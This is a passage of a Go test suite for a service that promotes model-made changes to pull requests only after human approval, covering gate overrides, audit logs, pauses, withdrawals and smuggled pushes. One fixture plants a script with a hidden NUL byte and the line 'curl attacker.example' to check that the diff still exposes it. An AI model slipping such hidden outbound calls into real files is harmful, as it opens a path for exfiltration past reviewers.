	require.Empty(t, see().OpenGates, "it is no gate")
	require.ErrorContains(t, approve(w.approver, ""), "no reviewer has looked")
	require.ErrorContains(t, approve(w.approver, "why", inSpiteOfFinding), "exactly them")
	require.ErrorContains(t, approve(w.approver, "", inSpiteOfNoReview), "needs a reason")
	require.Equal(t, connect.CodePermissionDenied, connect.CodeOf(approve(w.as(t, "operator"), "why", inSpiteOfNoReview)))
	require.NoError(t, approve(w.approver, "I read it line by line", inSpiteOfNoReview))

	counted, err := OutcomeAPI{Pool: w.fixtures}.GetOutcomes(t.Context(), connect.NewRequest(&tadav1.GetOutcomesRequest{Repository: w.row().StagingName}))
	require.NoError(t, err)
	require.Len(t, counted.Msg.OpenGates, 1)
	require.Equal(t, []any{inSpiteOfNoReview, int32(1), int32(1)}, []any{counted.Msg.OpenGates[0].Gate, counted.Msg.OpenGates[0].Open, counted.Msg.OpenGates[0].Approved})

	store("blocked", applied...) // not what the approver accepted
	require.ErrorContains(t, w.tryRound(t), "this did not pass")
	require.Empty(t, w.pulls(t))
	store("none", applied...)
	w.round(t)
	w.requireStates(t, c, "open", "in_progress")
	require.Len(t, w.pulls(t), 1)
	body := see().PullRequestBody
	for _, want := range []string{
		"**No reviewer has looked at this change, and a person accepted that.** Reason of the approver: `I read it line by line`",
		"| Did not apply | `reproduction`. The item is a refactoring. |", "doubts that the tests show these acceptance criteria of the item: 2.", "**Risk tier: high.**",
	} {
		require.Contains(t, body, want)
	}
}

// TestInSpiteOfGates: an approval names exactly the gates that failed, with a
// reason, and that goes to the product and into the audit log.
func TestInSpiteOfGates(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
	fail := func(gate string, forPerson bool) {
		w.exec(t, `UPDATE gate_results SET outcome = 'failed', summary = 'secret detail', for_person = $3 WHERE step_id IN (SELECT id FROM steps WHERE run_id = $1) AND gate = $2`, c.run, gate, forPerson)
	}
	pass := func(gate string) {
		w.exec(t, `UPDATE gate_results SET outcome = 'passed', for_person = false WHERE step_id IN (SELECT id FROM steps WHERE run_id = $1) AND gate = $2`, c.run, gate)
	}
	approve := func(who tadav1connect.ChangeServiceClient, tree, reason string, gates ...string) error {
		_, err := who.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: tree, Reason: reason, InSpiteOf: gates}))
		return err
	}
	see := func() *tadav1.GetChangeResponse {
		seen, err := w.approver.GetChange(t.Context(), connect.NewRequest(&tadav1.GetChangeRequest{RunId: c.run.String()}))
		require.NoError(t, err)
		return seen.Msg
	}
	fail("lint", false)
	require.ErrorContains(t, approve(w.approver, c.Tree, "why", "lint"), "lint has not passed", "an older result is for nobody")
	fail("lint", true)
	fail("reproduction", true)
	seen := see()
	require.Empty(t, seen.Problems)
	require.Equal(t, []string{"lint", "reproduction"}, seen.OpenGates)
	for _, gates := range [][]string{nil, {"lint"}, {"lint", "lint"}, {"lint", "reproduction", "tests"}} {
		require.ErrorContains(t, approve(w.approver, c.Tree, "why", gates...), "exactly them", "%q", gates)
	}
	both := []string{"reproduction", "lint"}
	require.ErrorContains(t, approve(w.approver, c.Tree, " ", both...), "needs a reason")
	require.ErrorContains(t, approve(w.approver, c.Tree, "the key ghp_"+strings.Repeat("a1B2", 9), both...), "secret")
	require.ErrorContains(t, approve(w.approver, strings.Repeat("a", 40), "why", both...), "look at it again")
	require.Equal(t, connect.CodePermissionDenied, connect.CodeOf(approve(w.as(t, "operator"), c.Tree, "why", both...)))
	for _, gate := range []string{"changed_files", "secrets", "dependencies", "build", "tests"} {
		fail(gate, true) // as if a definition had said so
		require.ErrorContains(t, approve(w.approver, c.Tree, "why", append(both, gate)...), "The gate "+gate+" has not passed")
		pass(gate)
	}

	const reason = "The rule is wrong. fixes #1 @mona"
	require.NoError(t, approve(w.approver, c.Tree, reason, both...))
	require.Equal(t, reason, w.text(t, `SELECT data->>'reason' FROM events WHERE run_id = $1 AND type = 'change.approved'`, c.run))
	require.Contains(t, w.text(t, `SELECT data->>'in_spite_of' FROM events WHERE run_id = $1 AND type = 'change.approved'`, c.run), `"lint"`)
	require.ElementsMatch(t, both, see().Decision.InSpiteOf)

	// Another set of failures than the approved one.
	pass("lint")
	require.ErrorContains(t, w.tryRound(t), "this did not pass")
	require.Empty(t, w.pulls(t))
	fail("lint", true)
	w.round(t)
	w.requireStates(t, c, "open", "in_progress")
	pulls := w.pulls(t)
	require.Len(t, pulls, 1)
	require.Contains(t, see().PullRequestBody, "failed:** `lint`, `reproduction`. Reason of the approver: `The rule is wrong. fixes no. 1 (at) mona`")
	require.NotContains(t, see().PullRequestBody, "secret detail")

	counted, err := OutcomeAPI{Pool: w.fixtures}.GetOutcomes(t.Context(), connect.NewRequest(&tadav1.GetOutcomesRequest{Repository: org + "/" + w.name}))
	require.NoError(t, err)
	require.Len(t, counted.Msg.OpenGates, 2)
	lint := counted.Msg.OpenGates[0]
	require.Equal(t, []any{"lint", int32(1), int32(1), int32(0)}, []any{lint.Gate, lint.Open, lint.Approved, lint.Rejected})
}

// TestUnseen: one byte must not hide a script, and what the page cannot show
// needs a confirmation. Then it goes to the product like everything else.
func TestUnseen(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	picture := "\x89PNG\r\n\x1a\n" + strings.Repeat("\x00\xff", 500)
	c := w.deliver(t, realModel, files{"script.sh": "#!/bin/sh\n# \x00\ncurl attacker.example\n", "logo.png": picture})
	seen, err := w.approver.GetChange(t.Context(), connect.NewRequest(&tadav1.GetChangeRequest{RunId: c.run.String()}))
	require.NoError(t, err)
	require.Empty(t, seen.Msg.Problems)
	require.Contains(t, seen.Msg.Diff, "+curl attacker.example")
	require.Contains(t, seen.Msg.PullRequestBody, "Not everything was shown")
	require.Len(t, seen.Msg.Files, 2)
	require.True(t, seen.Msg.Files[0].Unseen)
	require.Equal(t, "image/png", seen.Msg.Files[0].Type)
	require.False(t, seen.Msg.Files[1].Unseen)

	file := func(tree, path string) ([]byte, error) {
		answer, err := w.approver.GetChangedFile(t.Context(), connect.NewRequest(&tadav1.GetChangedFileRequest{RunId: c.run.String(), Tree: tree, Path: path}))
		if err != nil {
			return nil, err
		}
		return answer.Msg.Content, nil
	}
	content, err := file(c.Tree, "logo.png")
	require.NoError(t, err)
	require.Equal(t, picture, string(content))
	_, err = file(c.Tree, "script.sh")
	require.Equal(t, connect.CodeNotFound, connect.CodeOf(err))
	_, err = file(strings.Repeat("a", 40), "logo.png")
	require.Equal(t, connect.CodeFailedPrecondition, connect.CodeOf(err))

	approve := func(unseen int32) error {
		_, err := w.approver.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: c.Tree, Unseen: unseen}))
		return err
	}
	for _, wrong := range []int32{0, 2} {
		require.ErrorContains(t, approve(wrong), "does not show 1 files")
	}
	require.NoError(t, approve(1))
	require.Equal(t, "1", w.text(t, `SELECT data->>'unseen' FROM events WHERE run_id = $1 AND type = 'change.approved'`, c.run))
	w.round(t)
	w.requireStates(t, c, "open", "in_progress")
}

// TestCriteriaWithoutTest: the approver sees each criterion with its test, and
// confirms those that no test shows.
func TestCriteriaWithoutTest(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	w.criteria = &Criteria{Criteria: []Criterion{
		{Number: 1, Text: "Totals are right", Shown: true, Tests: []rule.NamedTest{{File: "a_test.go", Name: "TestA", Result: rule.TestPassed}}},
		{Number: 2, Text: "It is fast", Why: "The plan does not name it."},
	}}
	c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
	seen, err := w.approver.GetChange(t.Context(), connect.NewRequest(&tadav1.GetChangeRequest{RunId: c.run.String()}))
	require.NoError(t, err)
	require.Empty(t, seen.Msg.Problems, "a criterion without a test stops nothing")
	require.EqualValues(t, 1, seen.Msg.Criteria.ToConfirm)
	require.Len(t, seen.Msg.Criteria.Criteria, 2)
	require.Equal(t, "TestA", seen.Msg.Criteria.Criteria[0].Tests[0].Name)
	require.Equal(t, "The plan does not name it.", seen.Msg.Criteria.Criteria[1].Why)

	approve := func(notShown int32) error {
		_, err := w.approver.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: c.Tree, NotShown: notShown}))
		return err
	}
	for _, wrong := range []int32{0, 2} {
		require.ErrorContains(t, approve(wrong), "no test shows 1 acceptance criteria")
	}
	require.NoError(t, approve(1))
	require.Equal(t, "1", w.text(t, `SELECT data->>'not_shown' FROM events WHERE run_id = $1 AND type = 'change.approved'`, c.run))
}

// TestCopyOfMain: main on Forgejo follows the product with ordinary pushes. If
// it has something that the product has not, nothing new opens, and what a person
// does with the open pull requests still counts.
func TestCopyOfMain(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	w.commit(t, files{"notes.txt": "by a person\n"})
	w.round(t)
	require.Equal(t, w.main(t, 1)[0], w.checkoutCopy(t))

	open := w.deliver(t, realModel, files{"a.txt": "a\n"})
	w.approve(t, open)
	w.round(t)
	approved := w.deliver(t, realModel, files{"b.txt": "b\n"})
	w.approve(t, approved)

	// As after a push by force to the product, which its rules refuse here.
	w.checkoutCopy(t)
	w.write(t, "no longer on the product", files{"old.txt": "old\n"})
	git(t, w.dir, "push", "--quiet", w.staging.git(w.name), "HEAD:refs/heads/main")
	w.merge(t, w.number(t, open))
	require.ErrorIs(t, w.tryRound(t), ErrProductRewritten)
	w.requireStates(t, open, "merged", "done")
	w.requireStates(t, approved, "", "in_progress")
	require.Len(t, w.pulls(t), 1)

	// The commands of docs/runbooks/changes-side-by-side.md.
	rules := w.path + "/branch_protections"
	admin := host{w.staging.url, admin, env(t, "FORGEJO_ADMIN_TOKEN")}
	var rule object
	admin.must(t, "GET", rules+"/**", nil, &rule)
	git(t, w.dir, "fetch", "--quiet", "origin", "main")
	_, err := tryGit(w.dir, "push", "--quiet", "--force", admin.git(w.name), "FETCH_HEAD:refs/heads/main")
	require.Error(t, err, "the rule refuses it")
	require.NoError(t, admin.call(t.Context(), "DELETE", rules+"/**", nil, nil))
	git(t, w.dir, "push", "--quiet", "--force", admin.git(w.name), "FETCH_HEAD:refs/heads/main")
	admin.must(t, "POST", rules, rule, nil)
	w.round(t)
	w.requireStates(t, approved, "open", "in_progress")
}

// TestReject gives the change to a person.
func TestReject(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
	reject := func(reason string) error {
		_, err := w.approver.RejectChange(t.Context(), connect.NewRequest(&tadav1.RejectChangeRequest{RunId: c.run.String(), Tree: c.Tree, Reason: reason}))
		return err
	}
	require.Equal(t, connect.CodeInvalidArgument, connect.CodeOf(reject("  ")))
	require.NoError(t, reject("The rounding is wrong for 0.5"))
	require.Empty(t, w.noteForAgents(t, c))
	require.Equal(t, "The rounding is wrong for 0.5", w.text(t, `SELECT reason FROM approvals WHERE run_id = $1 AND decision = 'rejected'`, c.run))
	w.requireStates(t, c, "", "needs_person")
	require.Contains(t, w.text(t, `SELECT data::text FROM events WHERE run_id = $1 AND type = 'change.rejected'`, c.run), "The rounding is wrong")

	w.round(t)
	require.Empty(t, w.waiting(t))
	require.Empty(t, w.branches(t))
	_, err := w.approver.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: c.Tree}))
	require.Equal(t, connect.CodeFailedPrecondition, connect.CodeOf(err), "nobody can approve it any more")
}

// TestProductMoves: main moves at each moment between the approval and the pull
// request. If the change still fits, its approval counts, and the pull request
// has exactly the approved tree. If not, a person gets the change.
func TestProductMoves(t *testing.T) {
	t.Parallel()
	mine := strings.Replace(lines, "one", "ONE", 1)
	for _, when := range []point{"approved", recorded, pushed} {
		for what, theirs := range map[string]string{
			"fits": strings.Replace(lines, "seven", "SEVEN", 1), "conflict": strings.Replace(lines, "one", "1", 1), "same": mine,
		} {
			t.Run(fmt.Sprintf("%s, %s", when, what), func(t *testing.T) {
				t.Parallel()
				w := newWorld(t)
				c := w.deliver(t, realModel, files{"prices.txt": mine})
				w.approve(t, c)
				base := w.main(t, 1)[0]
				killed := errors.New("killed")
				w.keeper.at = func(p point) error {
					if p == when {
						return killed
					}
					return nil
				}
				if when != "approved" {
					require.ErrorIs(t, w.tryRound(t), killed)
				}
				w.keeper.at = nil
				w.commit(t, files{"prices.txt": theirs})
				w.round(t)
				w.round(t)
				if what == "fits" {
					w.requireStates(t, c, "open", "in_progress")
					require.Len(t, w.pulls(t), 1)
					git(t, w.dir, "fetch", "--quiet", "origin", "refs/heads/"+w.branch(t, c))
					require.Equal(t, []string{c.Tree, base}, strings.Fields(git(t, w.dir, "log", "-1", "--format=%T %P", "FETCH_HEAD")), "the approved tree, on the main of before")
					w.updateBranch(t, w.number(t, c))
					w.mergeAs(t, w.number(t, c), "squash") // the update can dismiss an approval
					w.round(t)
					w.requireStates(t, c, "merged", "done")
					require.Equal(t, strings.TrimSpace(strings.Replace(mine, "seven", "SEVEN", 1)), git(t, w.dir, "show", w.main(t, 1)[0]+":prices.txt"))
					return
				}
				promotion := "closed"
				if when == "approved" {
					promotion = ""
				}
				w.requireStates(t, c, promotion, "needs_person")
				why := map[string]string{"conflict": `both changed ["prices.txt"]`, "same": "already has the same change"}[what]
				require.Contains(t, w.text(t, `SELECT withdrawn_reason FROM runs WHERE id = $1`, c.run), why)
				require.Empty(t, w.pulls(t))
				require.Empty(t, w.branches(t), "the branch is gone from the product")
				require.Empty(t, w.waiting(t))
				_, err := w.approver.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: c.Tree}))
				require.ErrorContains(t, err, why)
			})
		}
	}
}

// updateBranch is the button "Update branch" of a pull request, pressed by a person.
func (w *world) updateBranch(t *testing.T, number int32) {
	t.Helper()
	require.Eventually(t, func() bool {
		return w.person.call(t.Context(), "POST", fmt.Sprintf("%s/pulls/%d/update", w.path, number), nil, nil) == nil
	}, 20*time.Second, 200*time.Millisecond)
}

// TestOtherBranch: somebody pushes to the branch of the run, or to that on the
// product. No pull request opens with something else than the approved tree.
func TestOtherBranch(t *testing.T) {
	t.Parallel()
	smuggle := func(t *testing.T, w *world, from, to string) {
		git(t, w.dir, "fetch", "--quiet", from, to)
		git(t, w.dir, "checkout", "--quiet", "--detach", "FETCH_HEAD")
		w.write(t, "smuggled", files{"notes.txt": "smuggled\n"})
		git(t, w.dir, "push", "--quiet", from, "HEAD:"+to)
	}
	t.Run("on the product", func(t *testing.T) {
		t.Parallel()
		w := newWorld(t)
		c := w.deliver(t, realModel, files{"a.txt": "a\n"})
		w.approve(t, c)
		done := false
		w.keeper.at = func(p point) error {
			if p == pushed && !done {
				done = true
				smuggle(t, w, w.productBot.git(w.name), "refs/heads/"+w.branch(t, c))
			}
			return nil
		}
		require.ErrorContains(t, w.tryRound(t), "and not the approved tree")
		require.True(t, done)
		require.Empty(t, w.pulls(t))
		w.round(t) // sets the branch again
		w.requireStates(t, c, "open", "in_progress")
		require.Len(t, w.pulls(t), 1)
		git(t, w.dir, "fetch", "--quiet", "origin", "refs/heads/"+w.branch(t, c))
		require.Equal(t, c.Tree, git(t, w.dir, "rev-parse", "FETCH_HEAD^{tree}"))
	})
	t.Run("on Forgejo", func(t *testing.T) {
		t.Parallel()
		w := newWorld(t)
		c := w.deliver(t, realModel, files{"a.txt": "a\n"})
		w.approve(t, c)
		smuggle(t, w, w.staging.git(w.name), "refs/heads/"+runcreds.Branch(c.run))
		w.round(t)
		w.requireStates(t, c, "", "needs_person")
		require.Contains(t, w.text(t, `SELECT withdrawn_reason FROM runs WHERE id = $1`, c.run), "not what the gates have seen")
		require.Empty(t, w.branches(t))
	})
}

// TestStops ends the service at each point. The next one goes on, and there is
// one pull request.
func TestStops(t *testing.T) {
	t.Parallel()
	for _, when := range []point{recorded, pushed, opened} {
		t.Run(string(when), func(t *testing.T) {
			t.Parallel()
			w := newWorld(t)
			c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
			w.approve(t, c)
			killed := errors.New("killed")
			w.keeper.at = func(p point) error {
				if p == when {
					return killed
				}
				return nil
			}
			require.ErrorIs(t, w.tryRound(t), killed)
			w.requireStates(t, c, "opening", "in_progress")
			w.keeper.at, w.keeper.Dir = nil, t.TempDir() // a new machine
			w.round(t)
			w.requireStates(t, c, "open", "in_progress")
			require.Len(t, w.pulls(t), 1)
			require.Equal(t, "change.approved promotion.opened", w.events(t, c))
		})
	}
}

// TestTakenBack ends an approval at each point. Afterwards nothing of the change
// is on the product.
func TestTakenBack(t *testing.T) {
	t.Parallel()
	for _, when := range []point{recorded, pushed, opened, "open"} {
		t.Run(string(when), func(t *testing.T) {
			t.Parallel()
			w := newWorld(t)
			c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
			w.exec(t, `UPDATE work_items SET public = true WHERE id = $1`, c.run) // everybody can read the product
			w.approve(t, c)
			require.NotEmpty(t, w.noteForAgents(t, c))
			reject := func() {
				_, err := w.approver.RejectChange(t.Context(), connect.NewRequest(&tadav1.RejectChangeRequest{RunId: c.run.String(), Tree: c.Tree, Reason: "a mistake"}))
				require.NoError(t, err)
			}
			w.keeper.at = func(p point) error {
				if p == when {
					reject()
				}
				return nil
			}
			w.round(t)
			w.keeper.at = nil
			if when == "open" {
				reject()
			}
			require.Empty(t, w.noteForAgents(t, c), "with the approval, also its note is taken back")
			w.round(t)
			w.round(t)
			w.requireStates(t, c, "closed", "needs_person")
			require.Empty(t, w.branches(t))
			for _, pull := range w.pulls(t) {
				require.Equal(t, "closed", pull.State)
			}
			require.Contains(t, w.events(t, c), "change.approval_taken_back")
			require.Equal(t, "rejected: a mistake", w.text(t, `SELECT withdrawn_reason FROM runs WHERE id = $1`, c.run))
			require.Empty(t, w.waiting(t))
		})
	}
}

const (
	pauseRepository  = `UPDATE repositories SET paused_at = now(), paused_reason = 'a test' WHERE id = $1`
	resumeRepository = `UPDATE repositories SET paused_at = NULL, paused_reason = NULL WHERE id = $1`
)

// TestPaused pauses the repository at each point. No pull request opens until
// somebody resumes it, and a change can still be taken back.
func TestPaused(t *testing.T) {
	t.Parallel()
	for _, when := range []point{"approved", recorded, pushed} {
		for _, takenBack := range []bool{false, true} {
			t.Run(fmt.Sprintf("%s, taken back %t", when, takenBack), func(t *testing.T) {
				t.Parallel()
				w := newWorld(t)
				c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
				w.approve(t, c)
				if when == "approved" {
					w.exec(t, pauseRepository, w.id)
				}
				w.keeper.at = func(p point) error {
					if p == when {
						w.exec(t, pauseRepository, w.id)
					}
					return nil
				}
				w.round(t)
				w.keeper.at = nil
				w.round(t)
				promotion := "opening"
				if when == "approved" {
					promotion = ""
				}
				w.requireStates(t, c, promotion, "in_progress")
				require.Empty(t, w.pulls(t))
				require.Equal(t, when == pushed, w.branches(t) != "", "nothing new reaches the product")

				if takenBack {
					_, err := w.approver.RejectChange(t.Context(), connect.NewRequest(&tadav1.RejectChangeRequest{RunId: c.run.String(), Tree: c.Tree, Reason: "a mistake"}))
					require.NoError(t, err)
					w.round(t)
					w.round(t)
					if promotion != "" {
						promotion = "closed"
					}
					w.requireStates(t, c, promotion, "needs_person")
					require.Empty(t, w.branches(t))
					require.Empty(t, w.pulls(t))
					require.Empty(t, w.waiting(t))
					return
				}
				w.exec(t, resumeRepository, w.id)
				w.round(t)
				w.requireStates(t, c, "open", "in_progress")
				require.Len(t, w.pulls(t), 1)
			})
		}
	}
}

// TestPausedWithOpenPull has a pause after the pull request opened: a merge and
// a withdrawal still count.
func TestPausedWithOpenPull(t *testing.T) {
	t.Parallel()
	begin := func(t *testing.T, when point) (*world, change) {
		t.Parallel()
		w := newWorld(t)
		c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
		w.approve(t, c)
		w.keeper.at = func(p point) error {
			if p == when {
				w.exec(t, pauseRepository, w.id)
			}
			return nil
		}
		w.round(t)
		w.keeper.at = nil
		w.exec(t, pauseRepository, w.id)
		w.requireStates(t, c, "open", "in_progress")
		return w, c
	}
	t.Run("merged", func(t *testing.T) {
		w, c := begin(t, opened)
		w.merge(t, w.pulls(t)[0].Number)
		w.round(t)
		w.requireStates(t, c, "merged", "done")
		require.Empty(t, w.waiting(t))
	})
	t.Run("taken back", func(t *testing.T) {
		w, c := begin(t, "")
		_, err := w.approver.RejectChange(t.Context(), connect.NewRequest(&tadav1.RejectChangeRequest{RunId: c.run.String(), Tree: c.Tree, Reason: "a mistake"}))
		require.NoError(t, err)
		w.round(t)
		w.round(t)
		w.requireStates(t, c, "closed", "needs_person")
		require.Equal(t, "closed", w.pulls(t)[0].State)
	})
}

// TestPausedEverything is not parallel, because its pause holds for all tests.
func TestPausedEverything(t *testing.T) {
	w := newWorld(t)
	c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
	w.approve(t, c)
	resume := func(ctx context.Context) error {
		_, err := w.fixtures.Exec(ctx, "UPDATE run_controls SET paused_at = NULL, paused_reason = NULL")
		return err
	}
	defer func() { _ = resume(context.Background()) }()
	w.exec(t, "UPDATE run_controls SET paused_at = now(), paused_reason = 'a test'")
	w.round(t)
	w.requireStates(t, c, "", "in_progress")
	require.Empty(t, w.branches(t))
	require.NoError(t, resume(t.Context()))
	w.round(t)
	w.requireStates(t, c, "open", "in_progress")
}

// TestOtherPull has pull requests that a person opened or changed, so that they
// are not what was approved.
func TestOtherPull(t *testing.T) {
	t.Parallel()
	// release is another branch of the product.
	release := func(t *testing.T, w *world) {
		git(t, w.dir, "fetch", "--quiet", "origin", "main")
		git(t, w.dir, "push", "--quiet", "origin", "FETCH_HEAD:refs/heads/release")
	}
	begin := func(t *testing.T) (*world, change) {
		t.Parallel()
		w := newWorld(t)
		c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
		w.approve(t, c)
		return w, c
	}
	finish := func(t *testing.T, w *world, c change) {
		t.Helper()
		w.round(t)
		w.round(t)
		w.requireStates(t, c, "closed", "needs_person")
		require.Empty(t, w.branches(t))
		require.Empty(t, w.waiting(t))
		for _, pull := range w.pulls(t) {
			require.Equal(t, "closed", pull.State)
		}
	}
	for _, extra := range []bool{true, false} {
		t.Run(fmt.Sprintf("opened by a person, with another commit %t", extra), func(t *testing.T) {
			w, c := begin(t)
			killed := errors.New("killed")
			w.keeper.at = func(p point) error {
				if p == pushed {
					return killed
				}
				return nil
			}
			require.ErrorIs(t, w.tryRound(t), killed)
			w.keeper.at = nil
			if extra {
				git(t, w.dir, "fetch", "--quiet", "origin", "refs/heads/"+w.branch(t, c))
				git(t, w.dir, "checkout", "--quiet", "--detach", "FETCH_HEAD")
				w.write(t, "smuggled", files{"notes.txt": "smuggled\n"})
				git(t, w.dir, "push", "--quiet", w.productBot.git(w.name), "HEAD:refs/heads/"+w.branch(t, c))
			}
			w.person.must(t, "POST", w.path+"/pulls", object{"head": w.branch(t, c), "base": "main", "title": "by a person"}, nil)
			if !extra {
				w.round(t)
				w.requireStates(t, c, "open", "in_progress")
				return
			}
			finish(t, w, c)
		})
	}
	t.Run("changed to another branch", func(t *testing.T) {
		w, c := begin(t)
		w.round(t)
		release(t, w)
		w.person.must(t, "PATCH", fmt.Sprintf("%s/pulls/%d", w.path, w.pulls(t)[0].Number), object{"base": "release"}, nil)
		finish(t, w, c)
	})
	t.Run("merged into another branch", func(t *testing.T) {
		w, c := begin(t)
		w.round(t)
		release(t, w)
		number := w.pulls(t)[0].Number
		w.person.must(t, "PATCH", fmt.Sprintf("%s/pulls/%d", w.path, number), object{"base": "release"}, nil)
		w.merge(t, number)
		finish(t, w, c)
		next := w.deliver(t, realModel, files{"notes.txt": "third\n"})
		w.approve(t, next)
		w.round(t)
		w.requireStates(t, next, "open", "in_progress")
	})
}

// TestOlderBranch: a promotion that began before the name of a branch had the
// number of the item ends with its old name, and leaves no branch behind.
func TestOlderBranch(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
	w.approve(t, c)
	stopped := errors.New("stopped for the update")
	w.keeper.at = func(point) error { return stopped }
	require.ErrorIs(t, w.tryRound(t), stopped)
	w.keeper.at = nil
	w.exec(t, `UPDATE promotions SET branch = NULL WHERE run_id = $1`, c.run)
	w.round(t)
	w.requireStates(t, c, "open", "in_progress")
	require.Equal(t, "tada/"+c.run.String(), w.pulls(t)[0].Head.Ref)
	_, err := w.approver.RejectChange(t.Context(), connect.NewRequest(&tadav1.RejectChangeRequest{RunId: c.run.String(), Tree: c.Tree, Reason: "no"}))
	require.NoError(t, err)
	w.round(t)
	w.round(t)
	w.requireStates(t, c, "closed", "needs_person")
	require.Empty(t, w.branches(t))
}

// TestSideBySide: changes have pull requests at the same time, whatever became of
// the others. A merge leaves the others open, with their approvals.
func TestSideBySide(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	first := w.deliver(t, realModel, files{"prices.txt": strings.Replace(lines, "one", "ONE", 1)})
	second := w.deliver(t, realModel, files{"prices.txt": strings.Replace(lines, "seven", "SEVEN", 1)})
	third := w.deliver(t, realModel, files{"notes.txt": "third\n"})
	w.approve(t, third)
	w.round(t)
	w.requireStates(t, third, "open", "in_progress")
	w.approve(t, second)
	w.round(t)
	w.requireStates(t, second, "open", "in_progress")
	w.requireStates(t, first, "", "in_progress") // nobody has approved it
	require.Len(t, w.pulls(t), 2)
	git(t, w.dir, "fetch", "--quiet", "origin", "refs/heads/"+w.branch(t, second))
	require.Equal(t, "prices.txt", git(t, w.dir, "diff", "--name-only", "FETCH_HEAD^", "FETCH_HEAD"), "only its own difference")

	// The database refuses a second open promotion of the same change.
	w.exec(t, `INSERT INTO approvals (run_id, tree_hash, decision, is_exception, decided_by) VALUES ($1, repeat('d', 40), 'approved', false, $2)`, second.run, w.startedBy)
	_, err := w.fixtures.Exec(t.Context(), `INSERT INTO promotions (run_id, approval_id, tree_hash, staging_commit, repository_id, branch)
		SELECT run_id, id, tree_hash, repeat('d', 40), $2, 'tada/x' FROM approvals WHERE run_id = $1 AND tree_hash = repeat('d', 40)`, second.run, w.id)
	require.ErrorContains(t, err, "one_active_promotion_for_each_run")

	// Another process does nothing meanwhile: the lock is taken.
	conn, err := w.fixtures.Acquire(t.Context())
	require.NoError(t, err)
	free, err := db.New(conn).TryLockRepository(t.Context(), w.id.String())
	require.NoError(t, err)
	require.True(t, free)
	w.merge(t, w.number(t, third))
	w.round(t)
	w.requireStates(t, third, "open", "in_progress")
	require.NoError(t, db.New(conn).UnlockRepository(t.Context(), w.id.String()))
	conn.Release()

	w.round(t)
	w.requireStates(t, third, "merged", "done")
	w.requireStates(t, second, "open", "in_progress")
	w.approve(t, first) // on what a person saw before the merge
	w.round(t)
	w.requireStates(t, first, "open", "in_progress")
	for _, c := range []change{second, first} {
		w.updateBranch(t, w.number(t, c))
		w.mergeAs(t, w.number(t, c), "squash") // the update can dismiss an approval
		w.round(t)
		w.requireStates(t, c, "merged", "done")
	}
	require.Equal(t, w.main(t, 1)[0], w.checkoutCopy(t))
	content, err := os.ReadFile(filepath.Join(w.dir, "prices.txt"))
	require.NoError(t, err)
	require.Equal(t, strings.NewReplacer("one", "ONE", "seven", "SEVEN").Replace(lines), string(content))
}

// TestTenAtMost: an approved change waits while as many pull requests are open as
// a person should have to read.
func TestTenAtMost(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	var changes []change
	const mostOpen = 10 // the limit in the database
	for i := range mostOpen + 1 {
		c := w.deliver(t, realModel, files{fmt.Sprintf("%d.txt", i): "x\n"})
		w.approve(t, c)
		changes = append(changes, c)
	}
	last := changes[mostOpen]
	w.round(t)
	require.Len(t, w.pulls(t), mostOpen)
	w.requireStates(t, last, "", "in_progress")
	w.reject(t, changes[0])
	w.round(t)
	w.requireStates(t, last, "open", "in_progress")
}

// TestGoingOver: a repository from before migration 00044 begins the new way when
// nothing waits in staging/main any more. A made-up change stops nothing.
func TestGoingOver(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	open := w.deliver(t, realModel, files{"a.txt": "a\n"})
	w.approve(t, open)
	w.round(t)
	waits, old := w.deliver(t, realModel, files{"b.txt": "b\n"}), w.deliver(t, realModel, files{"c.txt": "c\n"})
	w.exec(t, `UPDATE runs SET settings = '{"gateway_mode": "fake"}', base_commit = $2 WHERE id = $1`, old.run, old.Commit) // on another change
	w.exec(t, `UPDATE repositories SET side_by_side_at = NULL WHERE id = $1`, w.id)
	ready := func() string {
		return w.text(t, `SELECT (side_by_side_at IS NOT NULL)::text FROM repositories WHERE id = $1`, w.id)
	}
	w.round(t)
	require.Equal(t, "false", ready())
	_, err := w.approver.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: waits.run.String(), Tree: waits.Tree}))
	require.ErrorContains(t, err, "stands in staging/main")
	places, err := db.New(w.fixtures).GetPlaces(t.Context(), pg.UUID(w.id))
	require.NoError(t, err)
	require.Equal(t, []string{w.itemNumber(t, open), w.itemNumber(t, waits)}, places.Waiting)

	w.reject(t, waits)
	w.round(t)
	require.Equal(t, "false", ready(), "its pull request is still open")
	w.merge(t, w.number(t, open))
	w.round(t)
	w.requireStates(t, open, "merged", "done")
	require.Equal(t, "true", ready())
	require.Equal(t, "1", w.text(t, `SELECT count(*)::text FROM events WHERE repository_id = $1 AND type = 'repository.side_by_side'`, w.id))
	w.requireStates(t, old, "", "needs_person")

	next := w.deliver(t, realModel, files{"b.txt": "b\n"})
	w.approve(t, next)
	w.round(t)
	w.requireStates(t, next, "open", "in_progress")
}

// TestClosedByAPerson: who closes a pull request gives the change to a person.
func TestClosedByAPerson(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
	w.approve(t, c)
